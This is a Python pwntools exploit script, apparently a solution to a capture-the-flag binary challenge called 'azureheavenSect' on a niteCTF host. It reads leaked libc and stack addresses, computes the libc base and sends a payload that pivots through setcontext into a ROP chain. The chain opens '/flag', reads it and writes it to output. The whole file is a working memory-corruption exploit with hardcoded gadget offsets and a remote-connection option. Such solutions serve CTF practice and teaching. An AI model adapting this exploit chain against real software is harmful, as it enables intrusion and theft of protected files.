#!/usr/bin/env python3
import argparse
import struct

from pwn import ELF, context, process, remote


def p64(value):
    return struct.pack("<Q", value & 0xffffffffffffffff)


def put64(blob, offset, value):
    struct.pack_into("<Q", blob, offset, value & 0xffffffffffffffff)


def exploit(io, elf, libc):
    pointers = []
    while len(pointers) < 2:
        line = io.recvline(timeout=10)
        if not line:
            raise RuntimeError("service closed before sending its address leaks")
        for token in line.split():
            if token.startswith(b"0x"):
                pointers.append(int(token, 16))

    read_address, stack_buffer = pointers
    libc.address = read_address - libc.sym["read"]
    syscall = libc.sym["getppid"] + 9
    setcontext_61 = libc.sym["setcontext"] + 61
    pop_rax = libc.address + 0xDD337
    pop_rdi = libc.address + 0x10C08D
    pop_rsi = libc.address + 0x110B7D

    frame = stack_buffer
    fpregs = stack_buffer + 0x200
    chain = stack_buffer + 0x400
    path = stack_buffer + 0x800
    flag_buffer = stack_buffer + 0x1000

    payload = bytearray(0x10018)
    put64(payload, 0x68, -100)             # AT_FDCWD
    put64(payload, 0x70, path)
    put64(payload, 0x78, stack_buffer + 0x3000)
    put64(payload, 0x88, 0x100)            # openat flags, then read/write length
    put64(payload, 0xA0, chain)
    put64(payload, 0xA8, pop_rax)
    put64(payload, 0xE0, fpregs)
    struct.pack_into("<I", payload, 0x1C0, 0x1F80)

    rop = [
        257, syscall,                       # openat(AT_FDCWD, "/flag", O_NOCTTY)
        pop_rax, 0,
        pop_rdi, 3,
        pop_rsi, flag_buffer,
        libc.sym["read"],
        pop_rax, 1,
        pop_rdi, 1,
        pop_rsi, flag_buffer,
        syscall,                            # write(1, flag_buffer, 0x100)
        pop_rdi, 0,
        libc.sym["_exit"],
    ]
    for index, value in enumerate(rop):
        put64(payload, 0x400 + index * 8, value)
    payload[0x800:0x806] = b"/flag\0"
    put64(payload, 0x10000, setcontext_61)

    io.send(bytes(payload))
    return io.recvall(timeout=10)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--remote", action="store_true")
    parser.add_argument("--host", default="heavenly.nitectf.com")
    parser.add_argument("--port", type=int, default=1337)
    parser.add_argument("--directory", default="/tmp/heavenly-tribulation/handout-7")
    args = parser.parse_args()

    context.clear(arch="amd64")
    context.log_level = "error"
    elf = ELF(f"{args.directory}/azureheavenSect", checksec=False)
    libc = ELF(f"{args.directory}/libc.so.6", checksec=False)
    if args.remote:
        io = remote(args.host, args.port)
    else:
        io = process(
            [f"{args.directory}/ld-linux-x86-64.so.2", "--library-path", args.directory,
             f"{args.directory}/azureheavenSect"],
            env={"GLIBC_TUNABLES": "glibc.cpu.hwcaps=SHSTK"},
        )
    output = exploit(io, elf, libc)
    print(output.rstrip(b"\0").decode("latin-1"), end="")


if __name__ == "__main__":
    main()
